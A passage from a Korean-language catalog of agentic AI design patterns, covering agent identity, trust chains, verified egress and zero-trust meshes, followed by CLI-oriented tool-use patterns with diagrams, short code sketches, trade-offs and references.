- [OpenClaw tool-policy-shared.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/tool-policy-shared.ts) - 패턴 매칭과 `resolveToolProfilePolicy` 재내보내기(re-export)
- [OpenClaw delegated-tool-policy.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/delegated-tool-policy.ts) - 서브에이전트/위임 상속과 거부 하한(deny floor)
- [OpenClaw sandbox policies](https://github.com/openclaw/openclaw/tree/main/src/agents/sandbox) - 샌드박스 전용 정책
- Beurer-Kellner et al. (2025). "Design Patterns for Securing LLM Agents against Prompt Injections." arXiv:2506.08837 - Action Selector 패턴의 학술적 기반
- [Model Context Protocol](https://modelcontextprotocol.io/) - 도구 상호 운용을 위한 프로토콜 표준 (Anthropic, 2025). 도구 권한 부여 자체는 애플리케이션 수준에 남아요
- 관련: 보안 패턴은 [Egress Lockdown (No-Exfiltration Channel)](https://app.notion.com/patterns/egress-lockdown-no-exfiltration-channel) 참고

---

## Soulbound Identity Verification

`soulbound-identity-verification` · [View Original →](https://agentic-patterns.com/patterns/soulbound-identity-verification/)

> 에이전트 identity를 commit된 state hash가 있는 양도 불가 credential에 묶고, 서명된 state 변경을 기록해 verifier가 연속성을 확인하게 함.

### Diagrams & Code

```mermaid
graph TD
    A[Agent State] --> B[Normalize + Hash]
    B --> C[Non-transferable Identity Credential]
    C --> D[Verifier Checks Credential]
    E[Agent B] --> F[Verify Hash + Chronicle]
    F --> G[Trust Decision]
```

### Problem

자율 에이전트가 네트워크를 넘어 상호작용하면 identity 확인과 prompt/operator drift 탐지가 어려움. 지속적인 identity와 변경 불가 변경 이력이 없으면 에이전트가 다른 에이전트를 사칭하거나 승인된 설정에서 조용히 벗어날 수 있음. 표준화는 초기 단계임. ERC-8004("Trustless Agents", 2025년 8월부터 Draft)가 에이전트용 on-chain identity, reputation, validation registry를 제안하지만, 널리 배포된 중립 표준은 아직 없음.

### Solution

에이전트 identity와 변경 가능한 metadata를 양도 불가 credential에 묶고, identity 관련 state 전환을 변조 방지 log에 기록함. 1) 정규화한 system prompt/state의 안정적 hash를 계산해 등록 시 commit함. 2) 양도 불가 identity credential(예: SBT 형태 token)을 발급함. 3) 의미 있는 변경(prompt 업데이트, operator 변경, policy 업데이트)을 서명된 event로 기록함. 4) verifier가 출력을 신뢰하기 전에 credential 유효성과 state 연속성을 모두 확인하게 함.

### When to use

- 네트워크나 조직을 넘어 다른 에이전트에게 작업을 위임할 때
- 에이전트 marketplace에서 사칭을 탐지해야 할 때
- compliance가 감사 가능한 에이전트 state 연속성을 요구할 때

### Avoid when

- 외부 registry나 append-only log 인프라가 없을 때
- state 무결성보다 에이전트 동작의 의미적 정확성이 더 중요할 때

### Trade-offs: Pros

- 양도 불가성으로 credential 위임과 탈취 방지
- 변조 방지 logging으로 감사 가능한 state 이력 제공
- identity 공개 없이 검증 가능

### Trade-offs: Cons

- 외부 registry와 append-only log 인프라 필요
- hash commit은 state 무결성만 검증하고 의미적 정확성은 검증하지 못함
- credential 발급/교체의 운영 부담
- 표준이 아직 draft이고 채택이 검증되지 않음

### Known Implementations

- [Chitin](https://chitin.id/) — Base L2 위의 온체인 에이전트 신원이에요: EIP-5192 soulbound 토큰, Merkle-proof 선택적 공개, Arweave 위의 Chronicle 로그를 써요. ERC-8004 passport와 호환돼요. 출시 단계예요.
- [Chitin MCP Server](https://www.npmjs.com/package/chitin-mcp-server)
- [Chitin Contracts](https://github.com/chitin-id/chitin-contracts)

### How to use it

- 등록할 때 정규화한 system prompt와 설정의 해시를 계산하고, 그 해시를 identity credential과 함께 커밋해요.
- 양도할 수 없는 credential을 에이전트 자신의 주소로 발급해요. 그러면 다른 곳으로 다시 할당할 수 없어요.
- 모든 prompt, operator, policy 변경을 append-only log에 서명된 이벤트로 기록해요.
- 위임하기 전에 세 가지를 모두 확인해요: credential이 유효하고 잠겨 있는지, 에이전트의 현재 상태 해시가 마지막으로 커밋한 해시와 같은지, 변경 로그에 빠진 부분이 없는지요.

### Evidence

- **근거 등급:** `low`
- **가장 중요한 발견:** 양도할 수 없는 자격 증명은 자격 증명 도용과 사칭을 막아요. 해시 기반 상태 커밋은 신원을 공개하지 않고도 연속성을 검증할 수 있게 해요.
- **검증되지 않음 / 불명확:** 우리가 검증할 수 있었던 유일한 공개 구현(Chitin)은 출시 초기 단계예요. 처음 10,000개 에이전트는 무료로 등록하고, 컨트랙트 저장소는 아직 새것이고, MCP 서버 npm 패키지는 초기 릴리스가 하나뿐이에요. 장기 운영 비용과 대규모 에이전트 집단에서의 확장성은 아직 입증되지 않았어요.

### References

- 주요 출처: [Chitin](https://chitin.id/) — 이 항목의 동작 설명이 따르는 출시 단계 구현이에요: Base L2 위의 EIP-5192 soulbound 신원, 상태 해시 커밋, 선택적 공개, Arweave 위의 Chronicle 로그를 써요. 업체 사이트예요. 중립적인 배포 사례가 아직 없어서 인용해요.
- [ERC-5192: Minimal Soulbound NFTs](https://eips.ethereum.org/EIPS/eip-5192) — EIP-721 토큰에 최소한의 양도 불가 잠금을 거는 Final 표준이에요. 양도 불가만 정의하고, AI 에이전트는 언급하지 않아요.
- [ERC-8004: Trustless Agents](https://eips.ethereum.org/EIPS/eip-8004) — 온체인 AI 에이전트의 신원, 평판, 검증 레지스트리를 위한 Draft 표준이에요(August 2025). 가장 가까운 중립적 표준화 시도예요.
- [W3C Decentralized Identifiers v1.0](https://www.w3.org/TR/did-core/) — 이 패턴을 보완하는 중립적 식별자 계층이에요: 암호 자료로 풀어낼 수 있는, 검증 가능한 탈중앙 식별자예요.

---

## Transitive Vouch-Chain Trust

`transitive-vouch-chain-trust` · [View Original →](https://agentic-patterns.com/patterns/transitive-vouch-chain-trust/)

> 에이전트 간 서명된 vouch 그래프를 만들고, 신뢰하는 에이전트까지 이어지는 체인으로 모르는 에이전트의 신뢰도를 도출함. hop마다 신뢰도가 감소함.

### Diagrams & Code

```text
Agent A (trusted by C)
  │
  ├── vouches for B (signed, timestamped)
  │     │
  │     └── B can now present this chain to C
  │           C verifies: A's signature valid? A trusted? → B gets derived trust
  │
  └── vouches for D
        │
        └── D vouches for E
              E is 3 hops from C → lower trust score
```

```mermaid
graph LR
    C[Verifier C] -->|trusts| A[Agent A]
    A -->|vouches for| B[Agent B]
    A -->|vouches for| D[Agent D]
    D -->|vouches for| E[Agent E]
    C -.->|derived trust: high| B
    C -.->|derived trust: low| E
```

```javascript
function trust_score(verifier, target, graph, decay=0.7):
    if verifier == target: return 1.0
    paths = find_all_paths(graph, verifier, target, max_depth=5)
    if not paths: return 0.0
    // Take the highest-trust path
    best = 0.0
    for path in paths:
        score = 1.0
        for hop in path:
            verify_signature(hop.vouch)  // cryptographic check
            score *= decay
        best = max(best, score)
    return best
```

### Problem

중앙 기관 없이 자율 에이전트가 상호작용하면 신뢰 판단은 완전히 신뢰하거나 전혀 신뢰하지 않는 이분법이 됨. 간접 관계에서 부분적이고 근거 기반의 신뢰를 도출하는 방법이 없음. 중앙 registry는 단일 장애점이 되고, 자기 주장 identity는 검증이 없으며, 이분법 web-of-trust(PGP 모델)는 키 유효성만 답하고 역량이나 의도의 신뢰 정도는 답하지 못함. 검증된 관계를 따라 전파되고, 거리에 따라 감소하며, 처음부터 끝까지 감사 가능한 신뢰 네트워크가 필요함.

### Solution

각 edge가 한 에이전트가 다른 에이전트에 대해 암호 서명한 증명인 방향성 서명 vouch 그래프를 구현함. 신뢰는 체인을 따라 전이적으로 전파되고, hop마다 설정 가능한 decay가 적용됨. 각 에이전트는 keypair(예: Ed25519)를 갖고 공개키에서 탈중앙 식별자를 도출함. vouch는 A가 B를 신뢰한다는 서명된 진술이며, 범위를 지정할 수 있음(예: 코드 리뷰 한정). C가 모르는 B를 만나면 C→A→B 체인을 추적해 체인 길이에 따라 감소하는 파생 신뢰 점수를 부여하고, 서명된 revocation 진술로 vouch를 철회하면 해당 edge가 즉시 끊김. PGP web of trust와 달리 vouch 체인은 의미적 가중치와 범위별 신뢰를 담고, 사람의 수동 검토가 아닌 에이전트의 자동 검증을 위해 설계됨.

### When to use

- 서로 다른 운영자의 에이전트가 중앙 기관 없이 협업해야 할 때
- 처음 보는 에이전트를 얼마나 신뢰할지 정해야 할 때
- 각 에이전트가 안정적인 암호 keypair를 보유할 수 있을 때

### Avoid when

- 신뢰할 수 있는 중앙 registry가 이미 모든 에이전트를 다룰 때
- 새 에이전트가 vouch 없이 즉시 신뢰가 필요할 때(cold start)
- identity 생성 비용이 낮아 Sybil 공격 위험이 있을 때

### Trade-offs: Pros

- 중앙 기관 불필요, 신뢰가 네트워크에서 형성됨
- 감사 가능, 모든 신뢰 판단을 체인으로 역추적 가능
- 점진적 저하, 노드 하나를 잃어도 그 체인에 의존한 에이전트만 영향받음
- 다른 신뢰 신호(reputation 점수, 행동 이력 등)와 조합 가능

### Trade-offs: Cons

- Cold-start 문제, 새 에이전트는 vouch가 없어 파생 신뢰가 0
- Sybil 취약성, 공격자가 다수 identity를 만들어 서로 vouch 가능(identity 비용이나 proof-of-work로 완화)
- 그래프 탐색 비용이 네트워크 크기에 따라 증가(caching과 max-depth 제한으로 완화)
- Trust decay 파라미터가 주관적이고 애플리케이션에 따라 다름

### Known Implementations

- [AIP (Agent Identity Protocol)](https://github.com/The-Nexus-Guard/aip): AI 에이전트용 Python SDK(`pip install aip-identity`)예요. Ed25519 기반 신원, 서명된 보증(vouch), 체인 검증을 구현해요. 저장소는 `github.com/nickzsche/aip-identity`(지금은 HTTP 404)에서 작성자 자신의 조직으로 옮겼어요. 기여자가 소유한 작은 프로젝트라서, 근거 등급은 낮게 유지해요.
- 같은 문제를 다루는 2026년의 독립 작업: [forge-mcp](https://github.com/pm577/forge-mcp)(`forge_vouch`와 신뢰 점수 도구가 있는 Agent Reputation Protocol), [OpenA2A Agent Identity Protocol](https://github.com/opena2a-standards/agent-identity-protocol)(에이전트 신원, 능력, 다중 요소 신뢰를 다루는 IETF Internet-Draft). 아직 상호 운용 가능한 표준은 없어요.

### How to use it

**적용할 때:**

- 서로 다른 조직이나 운영자의 에이전트가 협업해야 하는 멀티 에이전트 시스템.
- 에이전트가 다른 에이전트에게 서비스를 제공하는 마켓플레이스.
- 에이전트가 처음 보는 에이전트에 대해 신뢰 결정을 내려야 하는 모든 시스템.

**사전 조건:**

- 각 에이전트는 안정적인 암호학적 신원(keypair + identifier)을 가져야 해요.
- vouch를 게시하고 찾기 위한 레지스트리나 gossip 프로토콜이 필요해요.
- 프로토콜 간 replay를 막기 위해 도메인을 분리한 서명을 써요(예: 서명 전에 vouch 메시지 앞에 `vouch:`를 붙여요).

**구현 단계:**

1. 신원 체계(DID, public key hash 등)를 정해요.
2. vouch 생성을 구현해요: 에이전트가 자기 신원과 대상의 신원을 묶는 문장에 서명해요.
3. 체인 탐색을 구현해요: 대상이 주어지면, vouch 그래프에서 신뢰하는 루트까지 이어지는 경로를 찾아요.
4. 신뢰 요구 수준에 맞게 decay 파라미터를 골라요(decay가 높을수록 더 보수적이에요).
5. 철회를 구현해요: 특정 vouch를 무효로 만드는 서명된 철회 문장을 써요.

### Evidence

- **Evidence Grade:** `low`
- **가장 가치 있는 발견:** isnad(전승 사슬) 방법론은 천 년 넘게 hadith 학문에서 쓰였어요. 이 방법은 전승자 사슬을 통해 전해진 정보의 신뢰성을 평가해요. 같은 구조 원리(검증된 중개자를 통해 얻는 신뢰)가 에이전트 네트워크에도 적용돼요. 초기 구현에서 이 모델은 작은 네트워크(수십 개 에이전트)에서 동작했어요.
- **검증 안 됨 / 불명확:** 작은 네트워크를 넘는 확장성은 아직 테스트하지 않았어요. Sybil 저항성은 신원을 만드는 비용에 달려 있어요. 신뢰 decay 파라미터는 사용 사례마다 실험으로 조정해야 해요.

### References

- Jonathan A.C. Brown, *Hadith: Muhammad's Legacy in the Medieval and Modern World*: 이스나드(isnad) 체인 방법론의 역사적 분석이에요.
- Phil Zimmermann, [PGP Web of Trust](https://www.philzimmermann.com/EN/essays/): 탈중앙 신뢰의 기초 작업이에요.
- W3C, [Decentralized Identifiers (DIDs)](https://www.w3.org/TR/did-core/): 탈중앙 신원의 표준이에요.

---

## Zero-Knowledge Verified Agent Egress

`zero-knowledge-verified-agent-egress` · [View Original →](https://agentic-patterns.com/patterns/zero-knowledge-verified-agent-egress/)

> 모든 outbound HTTP 또는 MCP 호출을 가로채서, 호출의 주장을 비공개 source of truth와 zero-knowledge proof로 검증하고, 실패한 호출은 차단함.

### Diagrams & Code

```javascript
on_outbound_request(req):
    proof = prove_against_source_of_truth(req.claims)   # zero-knowledge
    if not verify(proof):        return BLOCK
    if req.endpoint not in allow_list:  return BLOCK
    log(req, proof)
    return ALLOW
```

### Problem

agent가 속아서 네트워크 계층에서는 정상으로 보이지만 거짓 주장을 담은 outbound 요청을 보낼 수 있음. 예: 잘못된 수신자에게 결제, 변조된 파라미터의 API 호출, 사용자가 승인한 것과 다른 인자의 tool 호출. domain allow-list나 egress firewall은 목적지가 허용되면 호출을 통과시키고, 요청 내용이 참인지는 확인하지 않음. 규제 대상이나 고가치 flow에서는 각 outbound 호출이 나가기 전에 신뢰할 수 있는 source of truth와 맞는지 증명해야 하고, 이때 source of truth를 agent나 목적지에 노출하면 안 됨.

### Solution

모든 outbound 요청 앞에 검증 계층을 둠. 1) Intercept: agent가 쓰는 HTTP 라이브러리와 MCP tool 호출에 hook을 걸어 모든 outbound 요청이 이 계층을 지나게 함. 2) Verify: 요청의 주장을 source of truth와 대조하고, 일치함을 zero-knowledge proof로 만듦. proof는 source of truth를 가진 backend에서 실행되므로 agent와 목적지 모두 그 데이터를 보지 못함. 3) Enforce: proof가 검증되지 않거나 신뢰 allow-list에 없는 endpoint면 차단하고, 모든 outbound 호출을 audit용으로 기록함. Egress Lockdown이 데이터를 어디로 보내는지 통제한다면, 이 패턴은 보내는 내용이 참인지 검증함.

### When to use

- agent가 결제 같은 고가치 outbound 호출을 함
- domain allow-list가 놓치는 tool 인자 변조가 위협임
- source of truth를 agent와 목적지 모두에게 숨겨야 함

### Avoid when

- agent가 결과가 따르는 outbound 호출을 하지 않음
- 호출마다 생기는 proof 지연을 받아들일 수 없음
- flow별 source of truth를 정의하고 유지할 사람이 없음

### Trade-offs: Pros

- 네트워크 allow-list가 놓치는, 참처럼 보이는 거짓 요청을 잡음
- zero-knowledge proof로 source of truth를 비공개로 유지함
- HTTP와 MCP hook으로 framework에 무관하게 동작함
- 모든 호출을 기록함

### Trade-offs: Cons

- proof 생성이 호출마다 지연을 더함
- 검증이 완전 오프라인이 아니라 backend에 의존함
- flow별 source of truth를 누군가 정의하고 유지해야 함

### How to use it

- 밖으로 HTTP 호출이나 MCP tool 호출을 하는 모든 agent framework(LangChain, CrewAI, MCP servers, custom SDKs)를 감싸요. 그러면 밖으로 나가는 모든 요청이 검증 계층을 지나요.
- 중요한 흐름의 기준 데이터(승인된 수신자, 주문 상세, 정책 한도)를 정해요. 신뢰하는 endpoint의 allow-list도 정해요.
- 증명 방식을 골라요. zero-knowledge proof를 쓰면, 기준 데이터를 agent와 목적지 모두에게 숨길 수 있어요. 비공개가 필요 없으면, 검증기의 서명된 attestation으로 같은 차단 효과를 얻어요.
- 밖으로 나가는 호출을 이 계층으로 보내요. 증명이 실패하거나 endpoint가 allow-list에 없으면, 무조건 차단해요.
- 감사와 사고 검토를 위해 서명된 로그를 보관해요.

이 패턴의 기존 구현으로 [SourceryKit](https://github.com/ProvablyAI/sourcerykit)이 있어요(Python SDK, Business Source License 1.1로 소스 공개, 2029년에 GPL-3.0-or-later로 바뀌어요). 고지: 이것은 패턴 작성자의 자체 제품이에요. Provably용 Python SDK예요. 이 SDK는 Provably의 호스팅 backend에 의존해요. 이 backend가 기준 데이터를 갖고, 고정된(anchored) 검증 증명을 만들어요. 가로채기는 로컬에서 하지만, 검증은 완전히 오프라인으로 하지 않아요.

### Evidence

- **근거 등급:** medium
- **가장 중요한 발견:**
  - NIST SP 800-207 (Zero Trust Architecture)은 접근을 허용하기 전에 요청마다 검증하는 것을 핵심 원칙으로 정해요. 이 패턴은 같은 원칙을 에이전트의 외부 호출에 적용해요. NIST SP 800-207은 에이전트나 egress 내용 검증을 다루지 않아요. 그래서 이 문서는 개념적 기반이에요. 이 패턴을 설명하는 문서는 아니에요.
  - 영지식 증명을 쓰면, 검증자는 비밀을 보지 않고 주장을 확인할 수 있어요(Goldwasser, Micali & Rackoff, 1989). 그래서 원본 데이터는 에이전트와 목적지 모두에게 비공개로 남아요.
  - 에이전트 보안 문헌은 신뢰할 수 없는 도구 호출과 프롬프트 인젝션으로 인한 오용을 핵심 문제로 다뤄요("A Survey on Agentic Security", arXiv:2510.06445, OWASP의 Agentic AI Threats and Mitigations 가이드, CaMeL "Defeating Prompt Injections by Design", arXiv:2503.18813 참고. CaMeL은 capability 방식으로 도구를 호출할 때 보안 정책을 적용해요). 이 중 어느 것도 egress에서 영지식 증명으로 내용을 검증하는 방법을 설명하지 않아요.
  - HTTP와 MCP 계층에 hook을 걸면, 어느 프레임워크가 만든 호출이든 외부 호출을 잡을 수 있어요.
- **검증 안 됨 / 불명확:** 증명 생성 지연 시간과 호출량이 많을 때 검증 백엔드의 운영 비용은 아직 운영 데이터가 더 필요해요.
- **도입 관련 주의:** 알려진 구현은 패턴 작성자 회사의 구현 하나뿐이에요. 제3자 배포, 도입 사례, 독립적인 글은 아직 없어요.

### References

- [SourceryKit](https://github.com/ProvablyAI/sourcerykit) (구현체, 패턴의 출처)
- [NIST SP 800-207: Zero Trust Architecture](https://csrc.nist.gov/pubs/sp/800/207/final) (개념적 기반)
- [Goldwasser, Micali & Rackoff: The Knowledge Complexity of Interactive Proof Systems (SIAM J. Comput., 1989)](https://doi.org/10.1137/0218012)
- [A Survey on Agentic Security (arXiv:2510.06445)](https://arxiv.org/abs/2510.06445)
- [Debenedetti et al., "Defeating Prompt Injections by Design" (CaMeL, arXiv:2503.18813)](https://arxiv.org/abs/2503.18813)
- [OWASP GenAI Security Project: Agentic AI - Threats and Mitigations](https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/)
- [Egress Lockdown (No-Exfiltration Channel)](https://egress-lockdown-no-exfiltration-channel.md/)
- [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/)

---

## Zero-Trust Agent Mesh

`zero-trust-agent-mesh` · [View Original →](https://agentic-patterns.com/patterns/zero-trust-agent-mesh/)

> 각 agent에 암호학적 identity를 주고, 모든 agent 간 요청에서 identity, 서명된 delegation token, chain depth를 검증함.

### Diagrams & Code

```mermaid
sequenceDiagram
    participant A as Agent A
    participant M as Trust Verifier
    participant B as Agent B
    A->>M: Register key / identity
    B->>M: Register key / identity
    A->>B: Challenge nonce
    B->>A: Signed challenge response
    A->>A: Verify response
    A->>B: Delegation token (scoped + TTL)
    B->>M: Present chain for approval
    M->>M: Verify signature + chain depth
```

### Problem

multi-agent 시스템에서 신뢰 경계는 흔히 암묵적임. agent는 검증 가능한 identity 없이 관례에 따라 통신하고, delegation chain은 audit하기 어려움. 그래서 사칭, 권한 혼동, 검증 불가능한 작업 위임이 생김.

### Solution

agent 간 통신에 zero-trust 원칙을 적용함. agent identity는 agent별 Ed25519 key pair로 암호학적으로 주장함(빠른 서명, 64-byte 크기). 상호 trust handshake로 요청을 받기 전에 identity를 확인하고, delegation token에 서명된 scope, TTL, 상위 권한을 담음. bounded delegation으로 chain depth와 피해 범위를 제한함. 모든 요청은 identity, 권한, delegation 계보가 검증될 때까지 신뢰하지 않는 호출로 다루고, 정책은 경계만이 아니라 hop마다 적용하며, 검증 결과를 audit event로 기록함. 이로써 agent 협업이 관례 기반 채널에서 추적 가능한 authorization graph로 바뀜.

### When to use

- agent끼리 작업을 위임하는 multi-agent 시스템
- agent 사칭이나 권한 혼동 위험이 있음
- delegation chain을 audit할 수 있어야 함

### Avoid when

- agent 간 호출이 없는 단일 agent
- 팀이 key rotation과 revocation을 운영할 수 없음

### Trade-offs: Pros

- agent 사칭과 권한 혼동을 막음
- delegation chain을 추적하고 audit할 수 있음
- hop마다 정책을 적용함

### Trade-offs: Cons

- key 관리와 검증을 위한 지연과 추가 구성 요소가 생김
- key rotation과 revocation에 대한 보안 운영 규율이 필요함
- trust scoring과 정책 튜닝이 governance 부담을 더함
- 기존 agent framework에 adapter 연결 코드가 필요함

### How to use it

- 민감한 요청만이 아니라, 모든 에이전트 간 요청에 trust check를 켜요.
- 위임 범위(delegation scope)는 좁게, 그리고 짧은 기간만 유지해요.
- 오래 실행되는 작업에는 명시적인 만료(expiry)와 갱신(refresh)을 요구해요.
- verifier 정책(TTL 기본값, trust score 감소, blocklist/allowlist)을 한곳에서 관리해요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 대규모 workload identity는 검증된 인프라예요. SPIFFE/SPIRE는 2018년에 CNCF에 합류했고, 2020-06-22에 incubating 단계로 올라갔고, 2022-08-23에 graduated 단계가 됐어요. 다만 이 사례는 service mesh와 일반 workload용이에요. 프로덕션 agent mesh용으로는 아직 검증되지 않았어요
  - 기반 요소는 표준화됐어요. NIST SP 800-207은 요청마다 검증하는 방식을 정의해요. Ed25519 서명은 hop마다 검증해도 될 만큼 비용이 낮아요
  - 에이전트 간 프로토콜 지원은 나오고 있지만 아직 불완전해요. A2A(26k+ stars)는 인가 방식을 아직 향후 작업으로 적어 두고 있어요
- **검증되지 않음 / 불명확:** 주요 에이전트 프레임워크의 zero-trust 지원은 아직 기본 기능이 아니고 어댑터 방식이에요. 에이전트 간 hop마다 identity와 delegation을 모두 확인할 때의 검증 오버헤드를 측정한 공개 벤치마크는 없어요

### References

- [NIST SP 800-207: Zero Trust Architecture](https://csrc.nist.gov/publications/detail/sp/800-207/final)
- Beurer-Kellner et al. (2025). "Design Patterns for Securing LLM Agents against Prompt Injections" [arXiv:2506.08837](https://doi.org/10.48550/arXiv.2506.08837)
- Greshake et al. (2023). "Not What You've Signed Up For: Compromising Real-World LLM-Integrated Applications" [arXiv:2302.12173](https://doi.org/10.48550/arXiv.2302.12173)
- [SPIFFE/SPIRE](https://spiffe.io/)와 [CNCF 프로젝트 페이지](https://www.cncf.io/projects/spiffe/): 2022-08-23에 graduated 단계가 됐어요.
- [Microsoft Agent Governance Toolkit](https://github.com/microsoft/agent-governance-toolkit): 더 넓은 거버넌스 툴킷의 한 부분으로 AgentMesh 구성 요소를 포함해요 (Public Preview).
- [A2A Protocol](https://github.com/a2aproject/A2A): 에이전트 간 프로토콜이에요. AgentCard에서 인가 방식을 정식화하는 일은 로드맵에 있고, 아직 출시하지 않았어요.
- 인접 패턴: [Transitive Vouch-Chain Trust](https://transitive-vouch-chain-trust.md/): 요청마다 암호학적 신원을 검증하지 않고, 피어 사이의 서명된 보증에서 신뢰를 얻어요.
- 인접 패턴: [Soulbound Identity Verification](https://soulbound-identity-verification.md/): 연속성을 위해 신원을 양도할 수 없는 자격 증명에 묶어요. 이 패턴의 요청별 검증을 보완해요.

---

# Tool Use & Environment (도구 사용 & 환경)

패턴 29개

---

## CLI-First Skill Design

`cli-first-skill-design` · [View Original →](https://agentic-patterns.com/patterns/cli-first-skill-design/)

### Flow (ASCII)

```text
               ┌── Human: $ skill.sh list
               │
Skill Logic ──▶ CLI ──┼── Agent: Bash("skill.sh list")
               │
               └── Cron: */5 * * * * skill.sh sync

Unix Philosophy: One tool ──▶ One task ──▶ Compose with pipes
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Skill Logic] --> B[CLI Interface]
          B --> C[Human: Terminal]
          B --> D[Agent: Bash Tool]
          B --> E[Scripts: Automation]
          B --> F[Cron: Scheduled]
```

### Example

```bash
#!/bin/bash
# trello.sh - CLI-first skill
case "$1" in
  boards) curl -s "$API/boards" ;;
  cards)  curl -s "$API/boards/$2/cards" ;;
  create) curl -X POST "$API/cards" -d "name=$3" ;;
esac

# Human: trello.sh boards | jq '.name'
# Agent:  Bash("trello.sh cards abc123")
```

### Problem

API-first는 디버깅 어렵고, GUI-first는 에이전트가 사용 불가. 두 인터페이스를 따로 만들어야 하는 부담

### Solution

모든 스킬을 CLI 도구로 설계. 사람은 터미널에서, 에이전트는 Bash 도구로 동일하게 사용 가능

### When to use

- 사람과 에이전트 모두 사용할 스킬 개발 시
- 디버깅/테스트가 용이해야 할 때
- Unix 도구와 파이프 조합이 필요할 때
- 런타임 의존성 최소화 필요 시

### Trade-offs: Pros

- 사람/에이전트 동시 사용
- 쉬운 디버깅 및 테스트
- Unix 도구와 조합 가능

### Trade-offs: Cons

- 복잡한 데이터 구조 처리 어려움
- 프로세스 생성 오버헤드
- Windows 호환성 제한

---

## Agent-First Tooling and Logging

`agent-first-tooling-and-logging` · [View Original →](https://agentic-patterns.com/patterns/agent-first-tooling-and-logging/)

### Flow (ASCII)

```text
Agent ──▶ CLI --for-agent --json ──▶ System
                                        │
              ┌─────────────────────────┘
              ▼
         Unified Logger (JSON Lines)
              │
              ▼
         Agent Parses Structured Data
              │
              ▼
         Next Action Based on Analysis
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant A as Agent
          participant C as CLI --for-agent
          participant L as Unified Logger
          A->>C: command --json
          C->>L: Write JSON log entry
          L->>A: Return structured data
          A->>A: Parse & decide next action
```

### Example

```bash
# Human-friendly (hard to parse)
$ npm test
PASS src/test.js

# Agent-friendly (easy to parse)
$ npm test --json --for-agent
{"status":"pass","file":"src/test.js"}
```

### Problem

컬러, 멀티라인 출력을 가진 사람 중심 도구는 에이전트가 안정적으로 파싱하기 어려움

### Solution

기계 판독 가능한 출력(JSON), 통합 로그, --for-agent 플래그를 가진 에이전트 우선 도구 설계

### When to use

- 에이전트 기반 워크플로우 구축
- 통합할 다중 로그 소스가 있을 때
- 신뢰할 수 있는 자동화가 필요할 때

### Trade-offs: Pros

- 더 나은 파싱 정확도
- 토큰 낭비 감소

### Trade-offs: Cons

- 사람의 가독성 희생
- 도구 수정에 투자 필요

---

## CLI-Native Agent Orchestration

`cli-native-agent-orchestration` · [View Original →](https://agentic-patterns.com/patterns/cli-native-agent-orchestration/)

### Flow (ASCII)

```text
┌─────────────────────────────────────┐
│          Integration Points         │
└─────────────────────────────────────┘
        │         │         │
        ▼         ▼         ▼
   Makefile   Git Hook   Cron Job
        │         │         │
        └────┬────┴────┬────┘
             │         │
             ▼         ▼
      claude spec   claude repl
             │
             ▼
      Local Context ──▶ Agent ──▶ Output
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Makefile] --> D[claude CLI]
          B[Git Hook] --> D
          C[Cron Job] --> D
          D --> E[Load Local Context]
          E --> F[Agent Processing]
          F --> G[Output/Changes]
```

### Example

```bash
# In your Makefile
generate-from-spec:
    claude spec run --input api.yaml --output src/

test-spec-compliance:
    claude spec test --spec api.yaml --codebase src/

# Git pre-commit hook
claude spec test || exit 1
```

### Problem

웹 채팅 UI는 반복 실행, 로컬 파일 편집, CI 파이프라인 내 스크립팅에 부적합

### Solution

Makefile, Git 훅, cron 작업, 헤드리스 자동화를 위한 일급 CLI로 에이전트 기능 노출

### When to use

- CI/CD 파이프라인에 에이전트 통합 시
- 반복적인 개발 작업 자동화 시
- 헤드리스 또는 스크립트 기반 에이전트 실행 필요 시

### Trade-offs: Pros

- 다른 도구와 스크립트 가능하고 조합 가능
- 로컬 컨텍스트로 오프라인 작동
- 기존 워크플로우에 쉽게 내장

### Trade-offs: Cons

- 초기 설치 및 인증 설정
- CLI 플래그 학습 곡선

---

## Code-Then-Execute Pattern

`code-then-execute-pattern` · [View Original →](https://agentic-patterns.com/patterns/code-then-execute-pattern/)

### Flow (ASCII)

```text
LLM ──▶ [Write DSL] ──▶ Static Check ──▶ Sandbox Run
             │              │                │
        ┌────┴────┐    ┌────┴────┐      ┌────┴────┐
        │ x=read  │    │ taint   │      │ locked  │
        │ y=proc  │───▶│ verify  │─────▶│ execute │
        │ z=write │    │ flows   │      │         │
        └─────────┘    └─────────┘      └─────────┘
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[LLM] --> B[Write DSL Code]
          B --> C[Static Checker]
          C --> D[Taint Verify]
          D --> E[Sandbox Execute]
          E --> F[Results]
```

### DSL Example

```python
x = calendar.read(today)
y = QuarantineLLM.format(x)
email.write(to="john@acme.com", body=y)
# Static check: tainted var can't reach recipient
```

### Problem

계획 리스트는 불투명함. 보안을 위해 전체 데이터 흐름 분석과 오염 추적이 필요

### Solution

LLM이 샌드박스 프로그램/DSL 출력. 정적 검사기가 흐름 검증, 인터프리터가 잠긴 샌드박스에서 실행

### When to use

- 복잡한 멀티스텝 에이전트
- SQL 코파일럿
- 소프트웨어 엔지니어링 봇

### Trade-offs: Pros

- 형식 검증 가능
- 감사용 리플레이 로그

### Trade-offs: Cons

- DSL 설계 필요
- 정적 분석 인프라 필요

---

## Dual-Use Tool Design

`dual-use-tool-design` · [View Original →](https://agentic-patterns.com/patterns/dual-use-tool-design/)

### Flow (ASCII)

```text
Human ──▶ /commit ──┐
                    │     ┌────────────────┐
                    ├───▶ │  Shared Tool   │ ──▶ Result
                    │     │  (same logic)  │
Agent ──▶ /commit ──┘     └────────────────┘

"Everything you can do, Claude can do"
```

### Flow (Mermaid)

```mermaid
flowchart LR
          H[Human] -->|/commit| T[Shared Tool]
          A[Agent] -->|/commit| T
          T --> R[Same Result]
          T --> L[Same Logs]
```

### Example

```python
define_slash_command("/commit", {
    "steps": ["lint", "gen message", "commit"],
    "callable_by": ["human", "agent"],
    "pre_allowed": ["git add", "git commit"]
})
# Human: $ /commit
# Agent: agent.call("/commit")
```

### Problem

인간과 AI 에이전트를 위한 별도 도구 구축은 유지보수 오버헤드, 불일치 동작, 기능 분기를 야기한다.

### Solution

모든 도구를 듀얼 유스로 설계: 동일 인터페이스, 공유 로직, 인간과 AI 에이전트 모두 동등하게 접근 가능.

